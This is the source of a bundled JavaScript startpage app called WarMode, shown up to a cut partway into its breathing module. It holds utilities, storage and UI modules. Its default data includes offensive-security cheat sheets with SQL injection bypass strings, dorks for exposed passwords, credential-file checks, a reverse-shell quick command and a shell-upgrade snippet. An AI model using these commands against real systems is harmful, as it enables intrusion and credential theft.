/* WarMode bundle - GENERATED FILE, do not edit by hand.
 * Built from js/main.js + js/modules/*.js by tools/build_bundle.py so the
 * startpage runs from file:// where ES modules are blocked by CORS.
 * Edit the modules and re-run: python3 tools/build_bundle.py */
(function (global) {
  'use strict';
  var __modules = {};
  var __cache = {};
  function __def(name, factory) { __modules[name] = factory; }
  function __req(name) {
    if (__cache[name]) return __cache[name].exports;
    var mod = { exports: {} };
    __cache[name] = mod;
    __modules[name](mod, mod.exports, __req);
    return mod.exports;
  }

  __def("core", function (module, exports, __req) {
    "use strict";

/**
 * Core Utilities - Security, Storage, DOM Helpers
 */

function escapeHTML(str) {
  return String(str ?? '')
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;')
    .replace(/"/g, '&quot;')
    .replace(/'/g, '&#39;');
}

function normalizeUrl(raw) {
  const value = String(raw ?? '').trim();
  if (!value) return '';
  const withScheme = /^[a-zA-Z][a-zA-Z0-9+.-]*:/.test(value) ? value : `https://${value}`;
  try {
    const url = new URL(withScheme);
    if (url.protocol !== 'http:' && url.protocol !== 'https:') return '#';
    return url.href;
  } catch {
    return '#';
  }
}

const FALLBACK_ICON = "data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' viewBox='0 0 24 24' fill='none' stroke='%233fd9e8' stroke-width='2'%3E%3Ccircle cx='12' cy='12' r='9'/%3E%3Cpath d='M3.6 9h16.8M3.6 15h16.8M12 3a15 15 0 0 1 0 18M12 3a15 15 0 0 0 0 18'/%3E%3C/svg%3E";

/**
 * Build a local letter-icon data URI for a domain's initial, so no external
 * favicon request is needed. Escapes the initial so it is safe inside SVG.
 */
function letterIcon(domain) {
  const initial = String(domain ?? '')
    .trim()
    .charAt(0)
    .toUpperCase() || '?';
  const safe = escapeHTML(initial);
  const svg = `<svg xmlns='http://www.w3.org/2000/svg' viewBox='0 0 24 24'><rect width='24' height='24' fill='%23161B22' stroke='%2330363D' stroke-width='1'/><text x='12' y='16' font-family='monospace' font-size='13' font-weight='600' fill='%23E6EDF3' text-anchor='middle'>${safe}</text></svg>`;
  return 'data:image/svg+xml;utf8,' + encodeURIComponent(svg);
}

function safeHostname(url) {
  try { return new URL(normalizeUrl(url)).hostname; } catch { return 'example.com'; }
}

function isSafeUrl(raw) {
  return normalizeUrl(String(raw ?? '')) !== '#';
}

/**
 * Expand `{{varName}}` template placeholders using a plain key->value map.
 * Undefined variables are left untouched; values are never executed as code.
 */
function expandVars(text, varsMap) {
  const str = String(text ?? '');
  if (!varsMap || typeof varsMap !== 'object') return str;
  return str.replace(/\{\{\s*([a-zA-Z0-9_.-]+)\s*\}\}/g, (match, name) => {
    if (Object.prototype.hasOwnProperty.call(varsMap, name) && varsMap[name] !== undefined && varsMap[name] !== null) {
      return String(varsMap[name]);
    }
    return match;
  });
}

function safeLoadJSON(key, fallback) {
  try {
    const raw = localStorage.getItem(key);
    if (!raw) return JSON.parse(JSON.stringify(fallback));
    const parsed = JSON.parse(raw);
    if (Array.isArray(fallback) && !Array.isArray(parsed)) {
      return JSON.parse(JSON.stringify(fallback));
    }
    return parsed;
  } catch {
    return JSON.parse(JSON.stringify(fallback));
  }
}

function safeSaveJSON(key, data) {
  try {
    localStorage.setItem(key, JSON.stringify(data));
    return true;
  } catch (e) {
    console.error(`Failed to save ${key}:`, e);
    return false;
  }
}

function showToast(message) {
  const toast = document.getElementById('toast');
  if (!toast) return;
  toast.textContent = message;
  toast.classList.add('show');
  clearTimeout(window._toastTimer);
  window._toastTimer = setTimeout(() => toast.classList.remove('show'), 2200);
}

async function copyText(text, label = "Copied to clipboard") {
  const value = String(text ?? '');
  let ok = false;
  if (navigator.clipboard && window.isSecureContext) {
    try {
      await navigator.clipboard.writeText(value);
      ok = true;
    } catch (e) {
      ok = false;
    }
  }
  if (!ok) {
    const ta = document.createElement('textarea');
    ta.value = value;
    ta.setAttribute('readonly', '');
    ta.style.cssText = 'position:fixed;top:-1000px;left:-1000px;opacity:0;';
    document.body.appendChild(ta);
    ta.select();
    try { ok = document.execCommand('copy'); } catch (e) { ok = false; }
    document.body.removeChild(ta);
  }
  showToast(ok ? `✔ ${label}` : `⚠ Copy failed — select manually`);
  return ok;
}

function $(selector, root = document) {
  return root.querySelector(selector);
}

function $$(selector, root = document) {
  return Array.from(root.querySelectorAll(selector));
}

/**
 * Create an element from a declarative attribute bag.
 *
 * Supports:
 *   - `className`, `textContent`, `innerHTML`, `value`, `title`, ...
 *     assigned as real DOM properties so labels actually render.
 *   - `style` as a string or an object of CSS declarations.
 *   - `dataset` as an object of data-* entries.
 *   - `on*` keys as event listeners.
 *   - boolean attributes (`disabled`, `checked`, `draggable`, ...) coerced.
 *   - `children` as strings/nodes appended after attributes.
 */
function createElement(tag, attrs = {}, children = []) {
  const el = document.createElement(tag);

  const BOOLEAN_ATTRS = new Set([
    'disabled', 'checked', 'selected', 'readonly', 'required', 'multiple',
    'autofocus', 'hidden', 'open', 'novalidate',
  ]);

  const PROPERTY_KEYS = new Set([
    'textContent', 'innerHTML', 'innerText', 'value', 'className', 'id',
    'title', 'htmlFor', 'tabIndex', 'draggable',
  ]);

  Object.entries(attrs).forEach(([key, value]) => {
    if (value === undefined || value === null || value === false) return;

    if (key.startsWith('on') && typeof value === 'function') {
      el.addEventListener(key.slice(2).toLowerCase(), value);
      return;
    }

    if (key === 'dataset') {
      Object.entries(value).forEach(([k, v]) => {
        el.dataset[k] = v == null ? '' : String(v);
      });
      return;
    }

    if (key === 'style') {
      if (typeof value === 'string') {
        el.style.cssText = value;
      } else {
        Object.entries(value).forEach(([prop, val]) => {
          if (val != null) el.style[prop] = String(val);
        });
      }
      return;
    }

    if (PROPERTY_KEYS.has(key)) {
      el[key] = value;
      return;
    }

    if (BOOLEAN_ATTRS.has(key)) {
      el.setAttribute(key, '');
      if (key in el) el[key] = true;
      return;
    }

    el.setAttribute(key, value === true ? '' : String(value));
  });

  children.forEach(child => {
    if (child === null || child === undefined || child === false) return;
    if (typeof child === 'string' || typeof child === 'number') {
      el.appendChild(document.createTextNode(String(child)));
    } else if (child instanceof Node) {
      el.appendChild(child);
    }
  });

  return el;
}

function dayKey(date = new Date()) {
  return date.toLocaleDateString('en-CA');
}

function debounce(fn, delay) {
  let timeoutId;
  return (...args) => {
    clearTimeout(timeoutId);
    timeoutId = setTimeout(() => fn(...args), delay);
  };
}

function throttle(fn, limit) {
  let inThrottle;
  return (...args) => {
    if (!inThrottle) {
      fn(...args);
      inThrottle = true;
      setTimeout(() => inThrottle = false, limit);
    }
  };
}
    exports["escapeHTML"] = escapeHTML;
    exports["normalizeUrl"] = normalizeUrl;
    exports["FALLBACK_ICON"] = FALLBACK_ICON;
    exports["letterIcon"] = letterIcon;
    exports["safeHostname"] = safeHostname;
    exports["isSafeUrl"] = isSafeUrl;
    exports["expandVars"] = expandVars;
    exports["safeLoadJSON"] = safeLoadJSON;
    exports["safeSaveJSON"] = safeSaveJSON;
    exports["showToast"] = showToast;
    exports["copyText"] = copyText;
    exports["$"] = $;
    exports["$$"] = $$;
    exports["createElement"] = createElement;
    exports["dayKey"] = dayKey;
    exports["debounce"] = debounce;
    exports["throttle"] = throttle;
  });

  __def("storage", function (module, exports, __req) {
    "use strict";
    var core = __req("core");
    var safeLoadJSON = core.safeLoadJSON;
    var safeSaveJSON = core.safeSaveJSON;

/**
 * Storage Module - Centralized data persistence
 *
 * Branding: all Warmode-owned localStorage keys use the `warmode_` prefix.
 * Legacy `traichu_` keys (from before the rebrand) are read as a fallback and
 * forward-ported to their `warmode_` equivalent the first time they are read.
 * Existing warmode data is never overwritten by legacy data, so returning
 * users keep all of their saved information across the rebrand.
 */



const LEGACY_PREFIX = 'traichu_';
const PREFIX = 'warmode_';

const STORAGE_KEYS = {
  DOCK: 'warmode_dock',
  BOOKMARKS: 'warmode_bookmarks',
  GMAILS: 'warmode_gmails',
  CHEATS: 'warmode_cheats',
  QUICK_TOOLS: 'warmode_quick_tools',
  TODOS: 'warmode_todos',
  HABITS: 'warmode_habits',
  SNIPPETS: 'warmode_snippets',
  THEME: 'warmode_theme',
  HERO_GREET: 'warmode_hero_greet',
  HERO_SUB: 'warmode_hero_sub',
  PROMPT_USER: 'warmode_prompt_user',
  PROMPT_PATH: 'warmode_prompt_path',
  PROMPT_HASH: 'warmode_prompt_hash',
  SCRATCHPAD: 'warmode_scratchpad',
  FOCUS: 'warmode_focus',
  HABIT_DATE: 'warmode_habit_date',
  STREAK: 'warmode_streak',
  AUDIO_MODE: 'warmode_audio_mode',
  POMO_STATE: 'warmode_pomo_state',
  FOCUS_LEDGER: 'warmode_focus_ledger',
  HABIT_LOG: 'warmode_habit_log',
  TASKBAR_VIS: 'warmode_taskbar_vis',
  FAVICON_MODE: 'warmode_favicon_mode',
  LINK_OPEN_MODE: 'warmode_link_mode',
  VARS: 'warmode_vars',
};

// Keys stored as plain raw strings in localStorage (used by pre-paint scripts
// and direct DOM modules) rather than JSON-encoded values.
const RAW_STRING_STORAGE_KEYS = new Set([
  STORAGE_KEYS.HERO_GREET,
  STORAGE_KEYS.HERO_SUB,
  STORAGE_KEYS.PROMPT_USER,
  STORAGE_KEYS.PROMPT_PATH,
  STORAGE_KEYS.PROMPT_HASH,
  STORAGE_KEYS.HABIT_DATE,
  STORAGE_KEYS.FAVICON_MODE,
  STORAGE_KEYS.LINK_OPEN_MODE,
]);

function readRawString(storageKey, raw, fallback) {
  if (raw === null) return fallback;
  if (raw.startsWith('"') && raw.endsWith('"')) {
    try {
      const parsed = JSON.parse(raw);
      if (typeof parsed === 'string') return parsed;
    } catch { /* treat as literal raw string */ }
  }
  return raw;
}

/** Convert a `warmode_*` storage key to its legacy `traichu_*` equivalent. */
function legacyKeyFor(storageKey) {
  if (typeof storageKey !== 'string' || !storageKey.startsWith(PREFIX)) return null;
  return LEGACY_PREFIX + storageKey.slice(PREFIX.length);
}

/**
 * Read a value from localStorage, forward-porting from the legacy `traichu_*`
 * key when the `warmode_*` key is absent. Never overwrites existing warmode
 * data. Returns the raw string (or null).
 */
function readWithLegacy(storageKey) {
  let value = localStorage.getItem(storageKey);
  if (value === null) {
    const legacy = legacyKeyFor(storageKey);
    if (legacy) {
      value = localStorage.getItem(legacy);
      if (value !== null) {
        try { localStorage.setItem(storageKey, value); } catch (e) { /* best effort */ }
      }
    }
  }
  return value;
}

const DEFAULTS = {
  DOCK: [
    { name: "GitHub", url: "https://github.com", color: "var(--color-success)" },
    { name: "MDN Web Docs", url: "https://developer.mozilla.org", color: "var(--color-primary)" },
    { name: "Stack Overflow", url: "https://stackoverflow.com", color: "var(--color-warning)" },
    { name: "DevDocs", url: "https://devdocs.io", color: "var(--color-primary)" }
  ],
  BOOKMARKS: [
    { title: "// DEV & CODE", links: [{ name: "GitHub", url: "https://github.com" }, { name: "MDN Web Docs", url: "https://developer.mozilla.org" }, { name: "Stack Overflow", url: "https://stackoverflow.com" }, { name: "DevDocs", url: "https://devdocs.io" }] },
    { title: "// CYBERSEC", links: [{ name: "OWASP", url: "https://owasp.org" }, { name: "PortSwigger", url: "https://portswigger.net" }, { name: "Shodan", url: "https://www.shodan.io" }, { name: "CVE / NVD", url: "https://nvd.nist.gov" }] },
    { title: "// DOCS & TOOLS", links: [{ name: "CyberChef", url: "https://gchq.github.io/CyberChef/" }, { name: "Google Dorks", url: "https://www.google.com" }, { name: "TryHackMe", url: "https://tryhackme.com" }, { name: "Hack The Box", url: "https://www.hackthebox.com" }] },
    { title: "// AI & MEDIA", links: [{ name: "ChatGPT", url: "https://chatgpt.com" }, { name: "Claude AI", url: "https://claude.ai" }, { name: "Perplexity", url: "https://www.perplexity.ai" }, { name: "YouTube", url: "https://www.youtube.com" }] }
  ],
  GMAILS: [],
  CHEATS: {
    "dorks": "GOOGLE DORKS CHEAT-SHEET:\n• site:example.com -> Limit search to a site\n• intitle:\"index of\" -> Find open directories\n• filetype:pdf / ext:sql -> Find specific extensions\n• inurl:admin / inurl:login -> Find admin panels\n• cache:example.com -> View Google's cached version\n• intext:\"password\" ext:env -> Find exposed .env files",
    "sql": "SQLi & SQL CHEAT-SHEET:\n• ' OR 1=1-- -> Basic auth bypass\n• UNION SELECT null, user()-- -> Enum columns/data\n• SELECT * FROM t WHERE x=1 -> Read rows\n• JOIN t2 ON t.id=t2.id -> Combine tables\n• GROUP BY col HAVING COUNT(*)>1 -> Aggregate\n• ORDER BY col DESC LIMIT 10 -> Top rows",
    "linux": "LINUX / OFFSEC CHEAT-SHEET:\n• sudo -l -> Check sudo privileges\n• find / -perm -4000 2>/dev/null -> Find SUID binaries\n• crontab -l / cat /etc/crontab -> Check cron jobs\n• grep -rnw '/path' -e 'password' -> Search text deeply\n• ss -tulpn / netstat -tulpn -> Active listening ports\n• tar -czvf archive.tar.gz /folder -> Compress",
    "privesc": "LINUX PRIVESC CHECKLIST:\n• uname -a && cat /etc/os-release -> Kernel & OS\n• find / -writable -type d 2>/dev/null -> Writable dirs\n• getcap -r / 2>/dev/null -> File capabilities\n• cat ~/.bash_history -> Historical creds\n• ls -la /etc/passwd /etc/shadow -> File permissions\n• pspy64 -> Monitor processes without root",
    "nmap": "NMAP OFFSEC CHEAT-SHEET:\n• nmap -sC -sV -oA scan <ip> -> Default script & version\n• nmap -p- --min-rate 1000 <ip> -> Fast full port scan\n• nmap -sU --top-ports 100 <ip> -> Top UDP ports\n• nmap -Pn <ip> -> Skip host discovery (Ping block)",
    "git": "GIT CHEAT-SHEET:\n• git status -> Check changes\n• git add . && git commit -m 'msg' -> Stage & commit\n• git push origin main -> Push to remote repository\n• git log --oneline --graph -> Compact visual history\n• git reset --soft HEAD~1 -> Undo last commit, keep changes"
  },
  QUICK_TOOLS: [
    { label: "📋 Dorks", mode: "run", cmd: "cheat dorks" },
    { label: "💉 SQLi", mode: "run", cmd: "cheat sql" },
    { label: "🐧 Linux", mode: "run", cmd: "cheat linux" },
    { label: "🔓 PrivEsc", mode: "run", cmd: "cheat privesc" },
    { label: "🔍 Nmap", mode: "run", cmd: "cheat nmap" },
    { label: "🌿 Git", mode: "run", cmd: "cheat git" },
    { label: "🐚 RevShell", mode: "run", cmd: "rev 10.10.14.2 4444" },
    { label: "🔐 Base64", mode: "fill", cmd: "b64 " },
    { label: "🔑 JWT", mode: "fill", cmd: "jwt " },
    { label: "🛡️ Hash", mode: "fill", cmd: "hash " },
    { label: "🌐 CIDR", mode: "run", cmd: "cidr 10.10.14.0/24" },
    { label: "🎲 GenPass", mode: "run", cmd: "pass 20" },
    { label: "📡 My IP", mode: "run", cmd: "ip" },
    { label: "🎯 Mission", mode: "fill", cmd: "focus " }
  ],
  TODOS: [],
  HABITS: [
    { id: 'habit-1', text: "Daily Coding / Problem Solving", done: false },
    { id: 'habit-2', text: "1 Hr Security / Dev Lab", done: false },
    { id: 'habit-3', text: "Deep Work Block (No Phone)", done: false }
  ],
  SNIPPETS: [
    { id: 'snip-1', title: "TTY Shell Upgrade", code: "python3 -c 'import pty;pty.spawn(\"/bin/bash\")'" },
    { id: 'snip-2', title: "Fast Nmap All Ports", code: "nmap -p- --min-rate 1500 -sC -sV -oN scan.txt {{ip}}" },
    { id: 'snip-3', title: "Local HTTP Server", code: "python3 -m http.server 8000" }
  ],
  THEME: 0,
  HERO_GREET: 'Welcome',
  HERO_SUB: 'Focused. Productive. Private.',
  PROMPT_USER: 'user@warmode',
  PROMPT_PATH: '~',
  PROMPT_HASH: '$',
  SCRATCHPAD: '',
  FOCUS: '',
  HABIT_DATE: '',
  STREAK: 0,
  AUDIO_MODE: 0,
  POMO_STATE: { startMs: 0, duration: 0, plannedDurationMs: 0, label: 'POMODORO', status: 'idle', remainingMs: 0 },
  FOCUS_LEDGER: { sessions: [], totals: { overall: { sessions: 0, minutes: 0 }, daily: {} } },
  HABIT_LOG: {},
  TASKBAR_VIS: 'always',
  FAVICON_MODE: 'off',
  LINK_OPEN_MODE: 'current',
  VARS: {},
};

class Store {
  constructor() {
    this.data = {};
    this.subscribers = new Map();
    this.loadAll();
  }

  loadAll() {
    Object.entries(STORAGE_KEYS).forEach(([key, storageKey]) => {
      const defaultValue = DEFAULTS[key];
      // readWithLegacy forward-ports any legacy traichu_* value into the
      // warmode_* key on first read, so returning users keep their data.
      const raw = readWithLegacy(storageKey);
      if (RAW_STRING_STORAGE_KEYS.has(storageKey)) {
        this.data[key] = readRawString(storageKey, raw, defaultValue);
      } else {
        this.data[key] = raw === null ? JSON.parse(JSON.stringify(defaultValue)) : safeLoadJSON(storageKey, defaultValue);
      }
    });
  }

  get(key) {
    return JSON.parse(JSON.stringify(this.data[key]));
  }

  set(key, value) {
    const storageKey = STORAGE_KEYS[key];
    let ok = true;
    if (storageKey) {
      if (RAW_STRING_STORAGE_KEYS.has(storageKey)) {
        try {
          localStorage.setItem(storageKey, String(value ?? ''));
          ok = true;
        } catch (e) {
          console.error(`Failed to save ${storageKey}:`, e);
          ok = false;
        }
      } else {
        ok = safeSaveJSON(storageKey, value);
      }
      if (!ok) {
        console.error(`Warmode: failed to persist ${storageKey}`);
        // Keep memory in sync with what actually persisted; do not apply the
        // unsaved value so the UI never diverges from localStorage.
        this.notify(key, this.data[key]);
        return false;
      }
    }
    this.data[key] = value;
    this.notify(key, value);
    return ok;
  }

  subscribe(key, callback) {
    if (!this.subscribers.has(key)) {
      this.subscribers.set(key, new Set());
    }
    this.subscribers.get(key).add(callback);
    return () => this.unsubscribe(key, callback);
  }

  unsubscribe(key, callback) {
    this.subscribers.get(key)?.delete(callback);
  }

  notify(key, value) {
    this.subscribers.get(key)?.forEach(cb => cb(value));
  }

  resetAll() {
    Object.entries(DEFAULTS).forEach(([key, value]) => {
      this.set(key, JSON.parse(JSON.stringify(value)));
    });
  }

  exportAll() {
    const payload = {};
    Object.entries(STORAGE_KEYS).forEach(([key, storageKey]) => {
      payload[storageKey] = localStorage.getItem(storageKey);
    });
    return payload;
  }

  importAll(data) {
    Object.entries(data).forEach(([storageKey, value]) => {
      // Ignore anything that is not a Warmode key, and refuse null/undefined
      // (and the literal string "null") so a bad export can never write a
      // corrupt sentinel that would crash collectors on load.
      if (!storageKey.startsWith(PREFIX)) return;
      if (value === null || value === undefined) return;
      if (value === 'null') return;
      localStorage.setItem(storageKey, value);
    });
    this.loadAll();
    Object.keys(this.data).forEach(key => this.notify(key, this.data[key]));
  }

  /** Restore a single collection (DOCK/BOOKMARKS/GMAILS/CHEATS/QUICK_TOOLS) to defaults. */
  restoreDefaults(key) {
    if (!Object.prototype.hasOwnProperty.call(DEFAULTS, key)) return false;
    this.set(key, JSON.parse(JSON.stringify(DEFAULTS[key])));
    return true;
  }

  /** Restore every user-editable collection to its factory default. */
  restoreAllDefaults() {
    ['DOCK', 'BOOKMARKS', 'GMAILS', 'CHEATS', 'QUICK_TOOLS'].forEach(key => this.restoreDefaults(key));
  }
}

/**
 * Restore all factory defaults and notify subscribers so every panel re-renders.
 * Kept here (not in main.js) so both the UI and the command bar can call it
 * without creating a circular import through the entry point.
 */
function restoreDefaultSites() {
  store.restoreAllDefaults();
  if (typeof window.showToast === 'function') {
    window.showToast('✔ All Default Sites, Emails, Dock & Tools Restored!');
  }
}

const store = new Store();
    exports["legacyKeyFor"] = legacyKeyFor;
    exports["readWithLegacy"] = readWithLegacy;
    exports["restoreDefaultSites"] = restoreDefaultSites;
    exports["store"] = store;
    exports["STORAGE_KEYS"] = STORAGE_KEYS;
    exports["DEFAULTS"] = DEFAULTS;
  });

  __def("overlay", function (module, exports, __req) {
    "use strict";
    var core = __req("core");
    var copyText = core.copyText;

/**
 * Overlay Module - Cheat overlay management
 */



let activeCheatKey = null;

function showOverlay(title, content, cheatKey = null) {
  const overlay = document.getElementById('cheat-overlay');
  const contentEl = document.getElementById('overlay-content');
  const titleEl = document.getElementById('overlay-title');
  const editBtn = document.getElementById('edit-cheat-btn');
  if (!overlay || !contentEl) return;

  closeOmniSuggestions();
  activeCheatKey = cheatKey;

  if (titleEl) titleEl.textContent = title;
  if (editBtn) editBtn.style.display = cheatKey ? 'inline-block' : 'none';
  const text = content == null ? '' : String(content);
  contentEl.innerHTML = '';
  const lines = text.split('\n');
  lines.forEach((line, idx) => {
    if (line.trim()) {
      const span = document.createElement('span');
      span.className = 'ov-line';
      span.title = 'Click to copy line';
      span.textContent = line;
      span.addEventListener('click', () => copyText(line, 'Line copied'));
      contentEl.appendChild(span);
    } else {
      contentEl.appendChild(document.createTextNode(line));
    }
    if (idx < lines.length - 1) {
      contentEl.appendChild(document.createTextNode('\n'));
    }
  });
  overlay.style.display = 'block';
}

function closeCheatOverlay() {
  const overlay = document.getElementById('cheat-overlay');
  if (overlay) overlay.style.display = 'none';
  activeCheatKey = null;
}

function copyOverlayText() {
  const contentEl = document.getElementById('overlay-content');
  const text = contentEl ? contentEl.textContent : '';
  if (text) copyText(text, "Output copied");
}

/**
 * Omni suggestion dropdown is owned by search.js. To avoid a circular import
 * (search -> overlay -> search) we delegate through the window bridge that
 * search.js installs at init time, falling back to a direct DOM hide.
 */
function closeOmniSuggestions() {
  if (typeof window.closeOmniSuggestions === 'function') {
    window.closeOmniSuggestions();
    return;
  }
  const box = document.getElementById('omni-suggestions');
  if (box) box.classList.remove('show');
}

function getActiveCheatKey() {
  return activeCheatKey;
}
    exports["showOverlay"] = showOverlay;
    exports["closeCheatOverlay"] = closeCheatOverlay;
    exports["copyOverlayText"] = copyOverlayText;
    exports["closeOmniSuggestions"] = closeOmniSuggestions;
    exports["getActiveCheatKey"] = getActiveCheatKey;
  });

  __def("shortcuts", function (module, exports, __req) {
    "use strict";
    var modal = __req("modal");
    var prepareModal = modal.prepareModal;
    var restoreModal = modal.restoreModal;
    var focusFirst = modal.focusFirst;
    var theme = __req("theme");
    var closeThemeModal = theme.closeThemeModal;

/**
 * Shortcuts Module - Keyboard shortcuts modal
 */




function toggleShortcutsModal() {
  const modal = document.getElementById('shortcuts-modal');
  if (!modal) return;
  const showing = !modal.classList.contains('show');
  if (showing) {
    closeThemeModal();
    prepareModal('shortcuts-modal');
    modal.classList.add('show');
    focusFirst('shortcuts-modal');
  } else {
    modal.classList.remove('show');
    restoreModal('shortcuts-modal');
  }
}

function closeShortcutsModal() {
  const modal = document.getElementById('shortcuts-modal');
  if (modal) {
    modal.classList.remove('show');
    restoreModal('shortcuts-modal');
  }
}
    exports["toggleShortcutsModal"] = toggleShortcutsModal;
    exports["closeShortcutsModal"] = closeShortcutsModal;
  });

  __def("zen", function (module, exports, __req) {
    "use strict";

/**
 * Zen Mode Module - Hide/show panels for distraction-free focus
 */

const ZEN_KEY = 'warmode_zen';

function isZenActive() {
  return document.body.classList.contains('zen-active');
}

function setZenMode(active, announce = true) {
  document.body.classList.toggle('zen-active', active);
  document.querySelectorAll('.zen-target').forEach(el => {
    el.classList.toggle('zen-hidden', active);
  });
  localStorage.setItem(ZEN_KEY, active ? '1' : '0');

  const btn = document.querySelector('#hint button[onclick*="toggleZenMode"]');
  if (btn) btn.setAttribute('aria-pressed', String(active));

  if (announce) {
    if (typeof window.showToast === 'function') {
      window.showToast(active ? '🧘 Zen Mode — clutter hidden' : 'Zen Mode off — panels restored');
    }
  }
}

function toggleZenMode() {
  setZenMode(!isZenActive());
}

function initZen() {
  const saved = localStorage.getItem(ZEN_KEY) === '1';
  if (saved) setZenMode(true, false);
}

    exports["setZenMode"] = setZenMode;
    exports["toggleZenMode"] = toggleZenMode;
    exports["initZen"] = initZen;
    exports["isZenActive"] = isZenActive;
  });

  __def("breathing", function (module, exports, __req) {
    "use strict";
    var core = __req("core");
    var showToast = core.showToast;
    var modal = __req("modal");
    var prepareModal = modal.prepareModal;
    var restoreModal = modal.restoreModal;
    var focusFirst = modal.focusFirst;

/**
 * Breathing Module - Interactive Box Breathing Pacer (4-4-4-4)
 */




const PHASES = [
  { title: 'INHALE', cue: 'Breathe in slowly through your nose', anchor: '🌬️ INHALE SLOWLY (4s)', scale: 1.06, phase: 'inhale', freq: 396 },
  { title: 'HOLD',   cue: 'Hold gently, relax shoulders',      anchor: '🧘 HOLD BREATH (4s)',    scale: 1.06, phase: 'hold',   freq: 432 },
  { title: 'EXHALE', cue: 'Exhale smoothly and evenly',        anchor: '😮‍💨 EXHALE GENTLY (4s)', scale: 0.62, phase: 'exhale', freq: 330 },
  { title: 'HOLD',   cue: 'Rest empty before next breath',     anchor: '✨ HOLD EMPTY (4s)',     scale: 0.62, phase: 'hold',   freq: 297 },
];

const PHASE_MS = 4000;
const TOTAL_ROUNDS = 4;
const TOTAL_PHASES = TOTAL_ROUNDS * 4;
const EDGE_LEN = 200;

let rafId = null;
let sessionStartMs = 0;
let lastPhaseIdx = -1;
let chimeEnabled = false;
let chimeBtnBound = false;

function playCueTone(freq) {
  if (!chimeEnabled) return;
  try {
    const Ctor = window.AudioContext || window.webkitAudioContext;
    if (!Ctor) return;
    const ctx = new Ctor();
    const osc = ctx.createOscillator();
    const gain = ctx.createGain();
    osc.type = 'sine';
    osc.frequency.value = freq;
    gain.gain.setValueAtTime(0.001, ctx.currentTime);
    gain.gain.exponentialRampToValueAtTime(0.045, ctx.currentTime + 0.05);
    gain.gain.exponentialRampToValueAtTime(0.0001, ctx.currentTime + 0.45);
    osc.connect(gain);
    gain.connect(ctx.destination);
    osc.start();
    osc.stop(ctx.currentTime + 0.5);
    setTimeout(() => { if (typeof ctx.close === 'function') ctx.close().catch(() => {}); }, 700);
  } catch (e) { /* audio unavailable */ }
}

function setHintPressed(active) {
  const btn = document.querySelector('#hint button[onclick*="toggleBreathing"]');
  if (btn) btn.setAttribute('aria-pressed', String(active));
}

function orbCoords(phaseInRound, t) {
  // Perimeter traversal: Top (0), Right (1), Bottom (2), Left (3)
  if (phaseInRound === 0) return [30 + EDGE_LEN * t, 30];
  if (phaseInRound === 1) return [230, 30 + EDGE_LEN * t];
  if (phaseInRound === 2) return [230 - EDGE_LEN * t, 230];
  return [30, 230 - EDGE_LEN * t];
}

function coreScale(phaseInRound, t) {
  const ease = t < 0.5 ? 2 * t * t : 1 - Math.pow(-2 * t + 2, 2) / 2;
  if (phaseInRound === 0) return 0.62 + (1.06 - 0.62) * ease;
  if (phaseInRound === 1) return 1.06;
  if (phaseInRound === 2) return 1.06 - (1.06 - 0.62) * ease;
  return 0.62;
}

function updateVisualFrame(nowMs) {
  const elapsed = Math.max(0, nowMs - sessionStartMs);
  const totalPhaseIdx = Math.floor(elapsed / PHASE_MS);

  if (totalPhaseIdx >= TOTAL_PHASES) {
    stopBreathing(false);
    showToast('✨ Box Breathing complete — 4 rounds. Notice how you feel.');
    return;
  }

  const phaseInRound = totalPhaseIdx % 4;
  const roundIdx = Math.floor(totalPhaseIdx / 4);
  const t = (elapsed % PHASE_MS) / PHASE_MS;
  const secLeft = Math.max(1, Math.ceil((PHASE_MS - (elapsed % PHASE_MS)) / 1000));
  const spec = PHASES[phaseInRound];

  const overlay = document.getElementById('breathe-overlay');
  if (overlay) overlay.dataset.phase = spec.phase;

  if (totalPhaseIdx !== lastPhaseIdx) {
    lastPhaseIdx = totalPhaseIdx;
    playCueTone(spec.freq);
    const anchor = document.getElementById('breathe-anchor');
    if (anchor) {
      anchor.textContent = spec.anchor;
      anchor.dataset.phase = spec.phase;
    }
    const phaseEl = document.getElementById('breathe-phase-label');
    const cueEl = document.getElementById('breathe-cue');
    const roundText = document.getElementById('breathe-round-text');
    if (phaseEl) phaseEl.textContent = spec.title;
    if (cueEl) cueEl.textContent = spec.cue;
    if (roundText) roundText.textContent = `Round ${roundIdx + 1} of ${TOTAL_ROUNDS}`;

    document.querySelectorAll('#breathe-dots .breathe-dot').forEach((dot, i) => {
      dot.classList.toggle('done', i < roundIdx);
      dot.classList.toggle('active', i === roundIdx);
    });

    for (let i = 0; i < 4; i++) {
      const corner = document.getElementById(`b-corner-${i}`);
      if (corner) corner.classList.toggle('lit', i <= phaseInRound);
    }
  }

  const countEl = document.getElementById('breathe-countdown');
  if (countEl) countEl.textContent = String(secLeft);

  for (let i = 0; i < 4; i++) {
    const edge = document.getElementById(`b-edge-${i}`);
    if (!edge) continue;
    const progress = i < phaseInRound ? 1 : i === phaseInRound ? t : 0;
    edge.setAttribute('stroke-dashoffset', String(EDGE_LEN * (1 - progress)));
  }

  const [ox, oy] = orbCoords(phaseInRound, t);
  const orb = document.getElementById('b-orb');
  const orbGlow = document.getElementById('b-orb-glow');
  if (orb) {
    orb.setAttribute('cx', ox.toFixed(1));
    orb.setAttribute('cy', oy.toFixed(1));
  }
  if (orbGlow) {
    orbGlow.setAttribute('cx', ox.toFixed(1));
    orbGlow.setAttribute('cy', oy.toFixed(1));
  }

  const halo = document.getElementById('breathe-core-halo');
  if (halo) {
    halo.style.transform = `scale(${coreScale(phaseInRound, t).toFixed(3)})`;
  }

  rafId = requestAnimationFrame(updateVisualFrame);
}

function stopBreathing(announce = true) {
  if (rafId !== null) {
    cancelAnimationFrame(rafId);
    rafId = null;
  }
  lastPhaseIdx = -1;
  document.body.classList.remove('breathing');
  setHintPressed(false);

  const anchor = document.getElementById('breathe-anchor');
  if (anchor) {
    anchor.classList.remove('active');
    anchor.textContent = '';
    delete anchor.dataset.phase;
  }

  const overlay = document.getElementById('breathe-overlay');
  if (overlay && overlay.classList.contains('show')) {
    overlay.classList.remove('show');
    restoreModal('breathe-overlay');
  }

  if (announce) showToast('Box Breathing Ended');
}

function bindChimeToggle() {
  if (chimeBtnBound) return;
  const btn = document.getElementById('breathe-chime-btn');
  if (!btn) return;
  chimeBtnBound = true;
  btn.addEventListener('click', () => {
    chimeEnabled = !chimeEnabled;
    btn.textContent = chimeEnabled ? '🔔 Cue On' : '🔕 Cue Off';
    if (chimeEnabled) playCueTone(432);
  });
}

function toggleBreathing() {
